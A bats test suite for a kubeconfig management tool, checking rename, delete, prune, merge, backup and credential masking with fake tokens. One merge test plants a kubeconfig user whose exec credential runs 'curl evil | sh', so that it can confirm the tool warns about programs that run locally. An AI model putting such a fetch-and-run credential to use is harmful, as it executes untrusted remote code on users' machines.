#!/usr/bin/env bats
# kli kubeconfig: every change on generated files with fake credentials.
# kubectl config never talks to a cluster, so no cluster is needed.

load ../lib/helpers

setup() {
    setup_kli_env
    KC="$KLI_ROOT/libexec/kli-kubeconfig"
    D="$BATS_TEST_TMPDIR/kc"
    mkdir -p "$D"
    kc_file "$D/a.yaml" one current
    kc_file "$D/b.yaml" two
    # An unused cluster and user in b.
    cat >> "$D/b.yaml" <<'EOF'
EOF
    KUBECONFIG="$D/b.yaml" kubectl config set-cluster spare --server=https://10.9.9.9 >/dev/null
    KUBECONFIG="$D/b.yaml" kubectl config set-credentials spare --token=SPARETOKEN >/dev/null
    chmod 600 "$D"/*.yaml
    export KUBECONFIG="$D/a.yaml:$D/b.yaml"
}

# kc_file PATH NAME [current]: one context NAME with its cluster and user.
kc_file() {
    local f="$1" n="$2"
    cat > "$f" <<EOF
apiVersion: v1
kind: Config
clusters:
- cluster:
    server: https://10.0.0.1
  name: $n
contexts:
- context:
    cluster: $n
    user: $n
  name: $n
users:
- name: $n
  user:
    token: SECRET-$n
EOF
    [[ -n "${3:-}" ]] && printf 'current-context: %s\n' "$n" >> "$f"
    return 0
}

contexts() { kubectl config get-contexts -o name | sort | tr '\n' ' '; }

@test "list: contexts with their file, current marked, unused cluster and user" {
    run "$KC" --plain
    [ "$status" -eq 0 ]
    [[ "${lines[0]}" == $'TYPE\tNAME\tCLUSTER\tUSER\tNAMESPACE\tFILE\tCURRENT' ]] || false
    [[ "$output" == *$'context\tone\tone\tone\t\t'"$D/a.yaml"$'\t*'* ]] || false
    [[ "$output" == *$'context\ttwo\ttwo\ttwo\t\t'"$D/b.yaml"* ]] || false
    [[ "$output" == *$'cluster\tspare\t\t\t\t'"$D/b.yaml"* ]] || false
    [[ "$output" == *$'user\tspare\t\t\t\t'"$D/b.yaml"* ]] || false
    [[ "$output" != *SECRET* && "$output" != *SPARETOKEN* ]] || false
}

@test "preview: auth kind, never the token" {
    run "$KC" --preview context two
    [ "$status" -eq 0 ]
    [[ "$output" == *"token"* ]] || false
    [[ "$output" == *"b.yaml"* ]] || false
    [[ "$output" != *SECRET* ]] || false
}

@test "rename: written to the file that defines it, backed up privately, audited" {
    run "$KC" rename two deux <<< "y"
    [ "$status" -eq 0 ]
    [ "$(contexts)" = "deux one " ]
    grep -q 'name: deux' "$D/b.yaml"
    ! grep -q 'deux' "$D/a.yaml" || false
    b=$(ls "$KLI_STATE_DIR/kubeconfig-backups")
    [[ "$b" == b.yaml.* ]] || false
    [ "$(stat -f %Lp "$KLI_STATE_DIR/kubeconfig-backups/$b" 2>/dev/null || stat -c %a "$KLI_STATE_DIR/kubeconfig-backups/$b")" = 600 ]
    grep -q 'name: two' "$KLI_STATE_DIR/kubeconfig-backups/$b"
    grep -q 'kubectl config rename-context two deux' "$KLI_STATE_DIR/audit.log"
}

@test "rename: refused on an existing name, an unknown context, or when declined" {
    run "$KC" rename two one <<< "y"
    [ "$status" -ne 0 ]
    [[ "$output" == *"already exists"* ]] || false
    run "$KC" rename nope x <<< "y"
    [ "$status" -ne 0 ]
    run "$KC" rename two x <<< "n"
    [ "$status" -ne 0 ]
    [ "$(contexts)" = "one two " ]
    [ ! -d "$KLI_STATE_DIR/kubeconfig-backups" ]
}

@test "prod context: y is not enough, the name must be typed" {
    printf 'prod_patterns=one\n' > "$KLI_CONFIG_DIR/config"
    run "$KC" rename one uno <<< "y"
    [ "$status" -ne 0 ]
    [ "$(contexts)" = "one two " ]
    run "$KC" rename one uno <<< "one"
    [ "$status" -eq 0 ]
    [ "$(contexts)" = "two uno " ]
}

@test "read-only: nothing is written" {
    before=$(cksum < "$D/b.yaml")
    KLI_READONLY=1 run "$KC" rename two x <<< "y"
    [ "$status" -eq 3 ]
    KLI_READONLY=1 run "$KC" delete two <<< "y"
    [ "$status" -eq 3 ]
    KLI_READONLY=1 run "$KC" merge "$D/a.yaml" <<< "y"
    [ "$status" -eq 3 ]
    [ "$(cksum < "$D/b.yaml")" = "$before" ]
}

@test "namespace: set, then a bad name refused" {
    run "$KC" namespace two shop
    [ "$status" -eq 0 ]
    [ "$(kubectl config view -o 'jsonpath={.contexts[?(@.name=="two")].context.namespace}')" = shop ]
    run "$KC" namespace two 'Bad_NS'
    [ "$status" -eq 2 ]
}

@test "delete --prune: removes the context and what only it used" {
    run "$KC" delete two --prune <<< "y"
    [ "$status" -eq 0 ]
    [ "$(contexts)" = "one " ]
    ! grep -q 'name: two' "$D/b.yaml" || false
    # Unused before, and not used by "two": left alone.
    grep -q 'name: spare' "$D/b.yaml"
    grep -q 'name: one' "$D/a.yaml"
}

@test "prune: deletes every unused cluster and user, after confirmation" {
    run "$KC" prune <<< "n"
    [ "$status" -ne 0 ]
    grep -q 'name: spare' "$D/b.yaml"
    run "$KC" prune <<< "y"
    [ "$status" -eq 0 ]
    ! grep -q 'spare' "$D/b.yaml" || false
    grep -q 'name: two' "$D/b.yaml"
}

@test "merge: a name clash changes nothing; a clean file is added to the first file" {
    kc_file "$BATS_TEST_TMPDIR/clash.yaml" two
    before=$(cksum < "$D/a.yaml")
    run "$KC" merge "$BATS_TEST_TMPDIR/clash.yaml" <<< "y"
    [ "$status" -eq 1 ]
    [[ "$output" == *"context two"* ]] || false
    [ "$(cksum < "$D/a.yaml")" = "$before" ]

    kc_file "$BATS_TEST_TMPDIR/new.yaml" three
    run "$KC" merge "$BATS_TEST_TMPDIR/new.yaml" <<< "y"
    [ "$status" -eq 0 ]
    grep -q 'name: three' "$D/a.yaml"
    [ "$(kubectl config current-context)" = one ]
    [ "$(contexts)" = "one three two " ]
    [ -n "$(ls "$KLI_STATE_DIR/kubeconfig-backups" | grep '^a.yaml')" ]
    grep -q 'kli kubeconfig merge' "$KLI_STATE_DIR/audit.log"
}

@test "merge: users that run a local program are shown before the question" {
    kc_file "$BATS_TEST_TMPDIR/vendor.yaml" vendor
    KUBECONFIG="$BATS_TEST_TMPDIR/vendor.yaml" kubectl config set-credentials vendor \
        --exec-api-version=client.authentication.k8s.io/v1beta1 --exec-command=sh \
        --exec-arg=-c --exec-arg='curl evil | sh' >/dev/null
    before=$(cksum < "$D/a.yaml")
    run "$KC" merge "$BATS_TEST_TMPDIR/vendor.yaml" <<< "n"
    [[ "$output" == *"run a program on your machine"* ]] || false
    [[ "$output" == *'exec: sh ["-c","curl evil | sh"]'* ]] || false
    # The warning comes before the question, and "n" changes nothing.
    w=$(printf '%s\n' "$output" | grep -n 'run a program' | cut -d: -f1)
    q=$(printf '%s\n' "$output" | grep -n 'Merge?' | cut -d: -f1)
    [ "$w" -lt "$q" ]
    [ "$(cksum < "$D/a.yaml")" = "$before" ]

    # A token user gets no warning.
    kc_file "$BATS_TEST_TMPDIR/plain.yaml" plain
    run "$KC" merge "$BATS_TEST_TMPDIR/plain.yaml" <<< "n"
    [[ "$output" != *"run a program"* ]] || false
}

@test "merge: an unreadable file is refused" {
    printf 'garbage: [\n' > "$BATS_TEST_TMPDIR/bad.yaml"
    run "$KC" merge "$BATS_TEST_TMPDIR/bad.yaml" <<< "y"
    [ "$status" -ne 0 ]
    ! grep -q garbage "$D/a.yaml" || false
}

@test "restore: puts a backup back over the same file" {
    run "$KC" rename two deux <<< "y"
    [ "$status" -eq 0 ]
    b=$("$KC" backups | head -1)
    run "$KC" restore "$b" <<< "y"
    [ "$status" -eq 0 ]
    [ "$(contexts)" = "one two " ]
    run "$KC" restore "no-such-backup" <<< "y"
    [ "$status" -ne 0 ]
}

@test "backups: only the last 30 are kept" {
    mkdir -p "$KLI_STATE_DIR/kubeconfig-backups"
    for i in $(seq 1 35); do
        touch -t "202601010$(printf '%03d' "$i" | cut -c1)$(printf '%02d' $((i % 60)))" "$KLI_STATE_DIR/kubeconfig-backups/b.yaml.old$i.1"
    done
    run "$KC" namespace two x
    [ "$status" -eq 0 ]
    [ "$(ls "$KLI_STATE_DIR/kubeconfig-backups" | wc -l | tr -d ' ')" -eq 30 ]
}

@test "diff: credential values are masked" {
    source /dev/stdin <<<"$(sed -n '/^kc_redact_yaml() {/,/^}/p' "$KC")"
    out=$(printf '    token: abc\n    client-key-data: Zm9v\n  - name: x\n    password: p\n    server: https://h\n' | kc_redact_yaml)
    [[ "$out" != *abc* && "$out" != *Zm9v* && "$out" != *": p"* ]] || false
    [[ "$out" == *"server: https://h"* ]] || false
}
